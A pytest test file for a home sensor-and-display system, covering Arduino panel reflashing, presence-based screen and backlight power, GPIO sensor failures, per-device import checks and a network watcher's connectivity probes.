def test_an_uno_that_lost_the_program_gets_it_and_one_that_never_takes_it_waits_an_hour(
    touch_pi: Clock, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock, flashed, takes = touch_pi, [], [True]
    monkeypatch.setattr(pt, "find_uno", lambda: "/dev/ttyACM0")
    monkeypatch.setattr(pt, "UsbPower", lambda real=pt.UsbPower: real(tmp_path / "not-a-pi"))
    monkeypatch.setattr(pt, "flash", flashed.append)
    cables: list[Cable] = []

    def opened(port: str, baud: int, **_: Any) -> Cable:
        cables.append(Cable(clock, pt.FIRMWARE if flashed and takes[0] else ""))
        return cables[-1]

    monkeypatch.setitem(sys.modules, "serial", SimpleNamespace(Serial=opened))
    clock.until = 60
    with pytest.raises(Stop):
        pt.run({"url": ""})
    assert flashed == ["/dev/ttyACM0"] and len(cables) == 2 and cables[1].sent[-1] != b"H"

    flashed.clear()
    takes[0] = False
    clock.now, clock.until, clock.slept = 0.0, 2 * HOUR, []
    with pytest.raises(Stop):
        pt.run({"url": ""})
    assert [s for s in clock.slept if s >= 20] == [20, 3600, 3600]  # flash memory wears: hourly
    assert len(flashed) == 3 * pt.FLASH_TRIES


def test_an_uno_that_stops_answering_is_gone(monkeypatch: pytest.MonkeyPatch) -> None:
    clock = Clock()
    monkeypatch.setattr(pt, "time", clock)
    cable = Cable(clock)
    panel = pt.Panel(cable)
    cable.version = "1"
    assert panel.hello() == "1"  # an older program: flashed by open_panel
    cable.version = ""
    assert panel.hello() == ""
    cable.write = lambda data: len(data)  # type: ignore[method-assign]
    with pytest.raises(pt.Gone):
        panel.fill(0, 0, 1, 1, (0, 0, 0))
    assert clock.now < 30


# ---- the power rule, for each device with a screen -----------------------------------------------


def test_the_touch_screen_goes_dark_and_a_tap_only_wakes_it_where_power_stays_on(
    touch_pi: Clock, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock, rated = touch_pi, []
    clock.until = 1100
    monkeypatch.setattr(pt, "rate", lambda *a: rated.append(a) or True)
    cable = Cable(clock)
    cable.taps = [(400, 50, 80)]  # where the finds' tile is
    here = SimpleNamespace(lit=lambda: not 100 <= clock.now < 1000)
    with pytest.raises(Stop):
        pt.session(pt.Panel(cable), "", chair=here)
    assert [on for _, on in cable.lit] == [False, True, False, True]
    for (t, _), due in zip(cable.lit, (100, 400, 400 + pt.WAKE_SECONDS, 1000), strict=True):
        assert due <= t < due + 2
    assert BLACK in cable.sent and rated == []


def test_the_touch_screen_loses_its_power_while_he_is_away_and_gets_it_back(
    touch_pi: Clock, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock = touch_pi
    ports = _usb(tmp_path / "pi")
    monkeypatch.setattr(pt, "UsbPower", lambda real=pt.UsbPower: real(tmp_path / "pi"))
    monkeypatch.setattr(pt, "find_uno", lambda: "/dev/ttyACM0")
    cables: list[Cable] = []
    monkeypatch.setattr(pt, "open_panel", lambda met: pt.Panel(cables.append(Cable(clock)) or cables[-1]))  # fmt: skip
    seen: list[tuple[float, str]] = []

    def lit() -> bool:
        seen.append((clock.now, ports[1].read_text()))
        return not 100 <= clock.now < 1000

    clock.until = 1100
    with pytest.raises(Stop):
        pt.run({"url": ""}, SimpleNamespace(lit=lit))
    assert len(cables) == 2 and cables[0].closed and cables[0].lit == []
    assert {p for t, p in seen if 101 <= t < 1000} == {"1"}  # off, light included
    assert {p for t, p in seen if t < 100 or t > 1001} == {"0"}
    assert ports[1].read_text() == "0" and any(s.startswith(b"F") for s in cables[1].sent)

    clock.now, clock.until = 0.0, 500  # the agent stops while the power is off
    with pytest.raises(Stop):
        pt.run({"url": ""}, SimpleNamespace(lit=lit))
    assert [p.read_text() for p in ports] == ["0"] * 5


def _chair() -> tuple[pi_agent.Chair, list[float]]:
    """The chair sensor on its own clock, as in test_screen (which the public copy leaves out)."""
    clock = [1000.0]
    c = pi_agent.Chair({}, lambda: clock[0])
    c.learn(0.7)
    return c, clock


def _look(c: pi_agent.Chair, clock: list[float], metres: float | None, seconds: float) -> None:
    for _ in range(max(1, int(seconds / 3))):
        clock[0] += 3
        c.feed(metres)


def test_the_small_screen_is_off_while_nobody_is_near_and_lit_when_the_sensor_goes_blind(
    service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    pytest.importorskip("PIL")  # draws with Pillow, which the public copy does without
    did: list[str] = []
    oled = SimpleNamespace(
        width=128, height=64, hide=lambda: did.append("hide"), show=lambda: did.append("show")
    )
    c, clock = _chair()
    steps: list[Any] = [(1.2, 90), (None, pi_agent.BLIND_SECONDS + 30)]
    texts = iter(range(1, 9))
    service.files[f"{AVATAR}/screen?v=3&sit="] = lambda: json.dumps({"text": f"Text {next(texts)}", "cut": 0.7}).encode()  # fmt: skip
    service.files[f"{AVATAR}/screen?v=3&sit=away"] = service.files[f"{AVATAR}/screen?v=3&sit="]

    def wait(seconds: float) -> bool:
        if steps:
            _look(c, clock, *steps.pop(0))
        return c.changed.is_set()

    monkeypatch.setattr(pi_agent, "draw", lambda dev, page, shift: did.append(page))
    monkeypatch.setattr(pi_agent, "SCREEN_SECONDS", 0)
    monkeypatch.setattr(c.changed, "wait", wait)
    pi_agent.screen_loop({"url": f"{AVATAR}/screen"}, oled, rounds=3, chair=c)
    assert did == ["Text 1", "hide", "Text 3", "show"]  # the sensor can't tell: lit


def test_a_loose_screen_wire_never_stops_the_pi(
    monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock(until=300)
    monkeypatch.setattr(pi_agent, "time", clock)

    def loose(cfg: Any, chair: Any = None) -> None:
        raise OSError(errno.EREMOTEIO, "Remote I/O error")

    monkeypatch.setattr(pi_agent, "screen_loop", loose)
    with pytest.raises(Stop):
        pi_agent.run_screen({"url": ""})
    assert clock.slept == [60] * 6  # the sixth passes the five minutes
    assert "screen: OSError" in capsys.readouterr().err


def _backlight(root: Path, level: str = "700") -> Path:
    panel = root / "intel_backlight"
    panel.mkdir(parents=True)
    for name, value in (("brightness", level), ("max_brightness", "1000"), ("bl_power", "0")):
        (panel / name).write_text(value)
    return panel


def test_the_laptop_screen_is_dark_while_he_is_away_and_lit_when_the_switch_stops(
    tmp_path: Path, service: Service, monkeypatch: pytest.MonkeyPatch
) -> None:
    clock = Clock()
    service.clock = clock
    panel = _backlight(tmp_path / "backlight")
    (tmp_path / "url").write_text(f"{AVATAR}/display\n")
    says = {(0, 100): b"here", (100, 1000): b"away", (1300, 2000): b"away"}
    service.files[f"{AVATAR}/display/desk"] = lambda: next(
        (b for (a, z), b in says.items() if a <= clock.now < z), b"unknown"
    )
    service.away = lambda: 1000 <= clock.now < 1300  # the Wi-Fi drops
    held, desks, stops, samples = [], [], [], []
    touches = [500.0]

    class Hands:
        def __init__(self) -> None:
            self.asked = 0.0

        def look(self) -> None:
            pass

        def hold(self, on: bool) -> None:
            held.append((clock.now, on))

        def wait(self, seconds: float) -> bool:
            clock.now += seconds
            while self.asked <= clock.now:  # the desk is asked beside, every ten seconds
                desks[0].ask()
                self.asked += light.POLL_S
            on = (panel / "bl_power").read_text(), (panel / "brightness").read_text()
            samples.append((clock.now, on == ("0", "700")))
            if clock.now >= 1500:
                stops[0]()  # systemd's SIGTERM
            if touches and clock.now >= touches[0]:
                touches.pop(0)
                return True
            return False

    monkeypatch.setattr(light, "time", clock)
    monkeypatch.setattr(light, "Backlight", lambda real=light.Backlight: real(panel.parent))
    monkeypatch.setattr(light, "Inputs", Hands)
    monkeypatch.setattr(light, "Path", lambda p: tmp_path / "url")
    monkeypatch.setattr(
        light,
        "threading",
        SimpleNamespace(
            Thread=lambda target, daemon: (
                desks.append(target.__self__) or SimpleNamespace(start=lambda: None)
            )
        ),  # fmt: skip
    )
    monkeypatch.setattr(
        light,
        "signal",
        SimpleNamespace(
            SIGTERM=15, signal=lambda sig, do: stops.append(lambda: do(sig, None))
        ),  # fmt: skip
    )
    with pytest.raises(SystemExit):
        light.main()

    def lit(at: float) -> bool:
        return [on for t, on in samples if t <= at][-1]

    assert lit(95) and not lit(115)  # away: the backlight itself, not just the picture
    assert lit(501) and lit(500 + light.AWAKE_S - 1) and not lit(500 + light.AWAKE_S + 2)
    assert not lit(1015) and lit(1035)  # three answers missed: nobody can tell, so lit
    assert lit(1299) and not lit(1312)  # the Wi-Fi is back, and he is still away
    assert (panel / "bl_power").read_text() == "0" and (panel / "brightness").read_text() == "700"
    assert [on for _, on in held if on] and held[-1][1] is True  # held while dark


def test_the_light_switch_follows_hands_plugged_in_and_out(monkeypatch: pytest.MonkeyPatch) -> None:
    ends: dict[str, tuple[int, int]] = {}
    there: set[str] = set()
    gone: set[int] = set()

    def opened(path: str, flags: int) -> int:
        r, w = os.pipe()
        os.set_blocking(r, False)
        ends[path.rsplit("/", 1)[1]] = (r, w)
        return r

    def read(fd: int, n: int) -> bytes:
        if fd in gone:
            raise OSError(errno.ENODEV, "No such device")
        return os.read(fd, n)

    closed: list[int] = []
    fake_os = SimpleNamespace(
        listdir=lambda d: sorted(there), open=opened, read=read,
        close=lambda fd: (closed.append(fd), os.close(fd)), O_RDONLY=os.O_RDONLY,
        O_NONBLOCK=os.O_NONBLOCK,
    )  # fmt: skip
    monkeypatch.setattr(light, "os", fake_os)
    monkeypatch.setattr(light, "can_wake", lambda name: name != "event9")  # a lid switch
    hands = light.Inputs()
    try:
        there |= {"event0", "event9", "mice"}
        hands.look()
        assert sorted(ends) == ["event0"]
        hands.hold(True)  # a pipe can't be held: it is let be, as one someone else holds
        assert not hands.wait(0)
        os.write(ends["event0"][1], b"x" * 48)
        assert hands.wait(0) and not hands.wait(0)  # its events are read away
        there.add("event1")
        hands.look()  # plugged in while held
        there.discard("event0")
        hands.look()
        assert closed == [ends["event0"][0]]
        os.write(ends["event1"][1], b"x")
        gone.add(ends["event1"][0])  # pulled out between the touch and the read
        assert hands.wait(0)
        assert closed[-1] == ends["event1"][0] and not hands.wait(0)
    finally:
        for _, w in ends.values():
            os.close(w)


def test_a_backlight_that_refuses_one_switch_still_goes_dark_by_the_other(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    panel = _backlight(tmp_path)
    (panel / "bl_power").unlink()
    (panel / "bl_power").mkdir()  # this driver has none to write
    light_ = light.Backlight(tmp_path)
    light_.set(False)
    assert (panel / "brightness").read_text() == "0" and not light_.lit
    light_.set(True)
    assert (panel / "brightness").read_text() == "700"
    assert "intel_backlight/bl_power" in capsys.readouterr().out
    real = light.Backlight
    monkeypatch.setattr(light, "Backlight", lambda: real(tmp_path / "none"))
    light.main()  # a plain monitor: nothing to switch, and it says so
    assert "no panel light" in capsys.readouterr().out


# ---- the Pi's senses: GPIO and libraries that may be missing -------------------------------------


def test_a_sense_whose_library_is_missing_reports_nothing(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in ("gpiozero", "bleak", "lgpio"):
        monkeypatch.setitem(sys.modules, name, None)  # importing it fails
    monkeypatch.setattr(pi_agent, "PINGS", {})
    monkeypatch.setattr(pi_agent, "WATCHES", {})

    def no_nmcli(*a: Any, **k: Any) -> Any:
        raise FileNotFoundError("nmcli")

    monkeypatch.setattr(pi_agent.subprocess, "run", no_nmcli)
    cfg = {
        "parts": [
            {"id": "d", "driver": "distance", "pins": {"trigger": 23, "echo": 24}, "keys": {"distance": "d"}},
            {"id": "p", "driver": "ping", "pins": {"sig": 22}, "keys": {"distance": "p"}},
            {"id": "m", "driver": "motion", "pins": {"out": 17}, "keys": {"motion": "m"}},
            {"id": "n", "driver": "noise", "pins": {"out": 27}, "keys": {"noises": "n"}},
        ],
        "builtin": ["ble_count", "wifi_count"],
    }  # fmt: skip
    pi_agent.open_watches(cfg)
    assert set(pi_agent.readings(cfg)) == {"_model"}


def test_a_distance_sensor_with_a_loose_wire_neither_hangs_nor_darkens(
    monkeypatch: pytest.MonkeyPatch, capsys: Any
) -> None:
    clock = Clock(until=200)
    monkeypatch.setattr(pi_agent, "time", clock)
    did: list[str] = []
    readings: list[Any] = [0.0, RuntimeError("echo pin"), 0.5, 0.5]

    class DistanceSensor:
        def __init__(self, echo: int, trigger: int, max_distance: float, partial: bool) -> None:
            assert partial  # without it a sensor that never echoes is waited for for ever
            did.append("open")
            got = readings.pop(0) if readings else 0.5
            if isinstance(got, Exception):
                raise got
            self.distance = got

        def close(self) -> None:
            did.append("close")

    class SmoothedInputDevice:
        @staticmethod
        def close(sensor: Any) -> None:
            did.append("stop")

    gpio = ModuleType("gpiozero")
    gpio.DistanceSensor, gpio.SmoothedInputDevice = DistanceSensor, SmoothedInputDevice  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "gpiozero", gpio)
    assert pi_agent.read_distance({"trigger": 23, "echo": 24}) is None  # no echo at all
    assert did == ["open", "stop", "close"]  # measuring stops before the pins go
    seat = pi_agent.Chair({"trigger": 23, "echo": 24}, clock=clock.monotonic)
    seat.learn(0.7)
    with pytest.raises(Stop):
        seat.run()
    assert 30 in clock.slept and seat.lit() and seat.metres() == 0.5
    assert "chair: RuntimeError: echo pin" in capsys.readouterr().err


# ---- what each program needs on its device -------------------------------------------------------

# Besides the standard library, and where its own docstring says each one comes from.
NEEDS: dict[str, dict[str, str]] = {
    "pi_agent.py": {
        "gpiozero": "gpiozero", "bleak": "bleak", "lgpio": "lgpio", "luma": "luma.oled",
        "PIL": "luma.oled",  # luma.oled draws with Pillow, which python3-luma.oled brings
        "touch": "touch.py",
    },
    "pi_touch.py": {"serial": "python3-serial", "PIL": "python3-pil"},
    "net_agent.py": {},
    "reader_agent.py": {},
    "box_agent.py": {"lab_worker": "lab_worker.py"},
    "lab_worker.py": {},
    "display_static/light.py": {},
}  # fmt: skip
# As each one is named on its device: the Pi's two files arrive as agent.py and touch.py.
DEPLOYED = {
    "pi_agent.py": ("agent.py", []), "pi_touch.py": ("touch.py", []),
    "net_agent.py": ("net_agent.py", []), "reader_agent.py": ("reader_agent.py", []),
    "box_agent.py": ("box_agent.py", ["lab_worker.py"]), "lab_worker.py": ("lab_worker.py", []),
    "display_static/light.py": ("light.py", []),
}  # fmt: skip


@pytest.mark.parametrize("name", NEEDS)
def test_each_program_imports_only_what_its_device_has(name: str) -> None:
    tree = ast.parse((SRC / name).read_text(encoding="utf-8"))
    doc = ast.get_docstring(tree) or ""
    assert all(said in doc for said in NEEDS[name].values())
    # box_agent's one exception: in the avatar's own tests lab_worker comes from the package.
    fallback = {
        id(n)
        for h in ast.walk(tree)
        if isinstance(h, ast.ExceptHandler)
        and isinstance(h.type, ast.Name)
        and h.type.id == "ImportError"  # fmt: skip
        for stmt in h.body
        for n in ast.walk(stmt)
    }
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            tops = [a.name.split(".")[0] for a in node.names]
        elif isinstance(node, ast.ImportFrom) and not node.level:
            tops = [str(node.module).split(".")[0]]
        else:
            continue
        for top in tops:
            if top in sys.stdlib_module_names or top in NEEDS[name]:
                continue
            assert (name, top) == ("box_agent.py", "research_scout") and id(node) in fallback, (
                f"{name} imports {top}"
            )


@pytest.mark.parametrize("name", DEPLOYED)
def test_each_program_starts_with_the_standard_library_alone(name: str, tmp_path: Path) -> None:
    as_named, beside = DEPLOYED[name]
    (tmp_path / as_named).write_bytes((SRC / name).read_bytes())
    for other in beside:
        (tmp_path / other).write_bytes((SRC / other).read_bytes())
    # -S: no site-packages, so neither this package nor any optional library is there.
    done = subprocess.run(
        [sys.executable, "-I", "-S", "-c",
         "import importlib, json, sys; sys.path.insert(0, sys.argv[1]); importlib.import_module(sys.argv[2]); "
         "print(json.dumps(sorted({m.split('.')[0] for m in sys.modules} - set(sys.stdlib_module_names))))",
         str(tmp_path), as_named.removesuffix(".py")],
        capture_output=True, text=True, timeout=60, check=False,
    )  # fmt: skip
    assert done.returncode == 0, done.stderr
    own = {as_named.removesuffix(".py"), *(b.removesuffix(".py") for b in beside), "__main__"}
    # _sysconfigdata_* is the standard library's own, named after the platform it was built for.
    assert {m for m in json.loads(done.stdout) if not m.startswith("_sysconfigdata")} == own


# ---- the network watcher's own looks -------------------------------------------------------------


def test_the_watcher_counts_a_refusal_as_an_answer_and_silence_as_none(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    there: dict[tuple[str, int], BaseException | None] = {
        ("10.0.0.1", 80): ConnectionRefusedError(), ("10.0.0.2", 80): TimeoutError(),
        ("10.0.0.3", 80): None, ("10.0.0.4", 80): OSError(errno.EHOSTUNREACH, "No route"),
    }  # fmt: skip

    class Open:
        def __enter__(self) -> Open:
            return self

        def __exit__(self, *a: Any) -> None:
            pass

    def connect(address: tuple[str, int], timeout: float) -> Open:
        failure = there[address]
        if failure is not None:
            raise failure
        return Open()

    def find(host: str, *a: Any) -> Any:
        if host == "gone.local":
            raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.3", 0))]

    monkeypatch.setattr(net_agent.socket, "create_connection", connect)
    monkeypatch.setattr(net_agent.socket, "getaddrinfo", find)
    assert [net_agent.answers(f"10.0.0.{n}", 80) for n in (1, 2, 3, 4)] == [True, False, True, False]  # fmt: skip
    assert net_agent.address("pi.local") == "10.0.0.3" and net_agent.address("gone.local") == ""
    monkeypatch.setattr(net_agent, "Path", lambda p: tmp_path / Path(p).name)
    assert not net_agent.router_answers() and net_agent.boot_seconds() == 0  # no /proc
    (tmp_path / "route").write_text(
        "Iface\tDestination\tGateway\tFlags\tRefCnt\tUse\tMetric\tMask\n"
        "eth0\t00000000\t0100000A\t0003\t0\t0\t100\t00000000\n"
    )  # fmt: skip
    (tmp_path / "uptime").write_text("12345.67 4000.00\n")
    there[("10.0.0.1", 443)] = there[("10.0.0.1", 53)] = None
    assert net_agent.router_answers() and net_agent.boot_seconds() == 12345
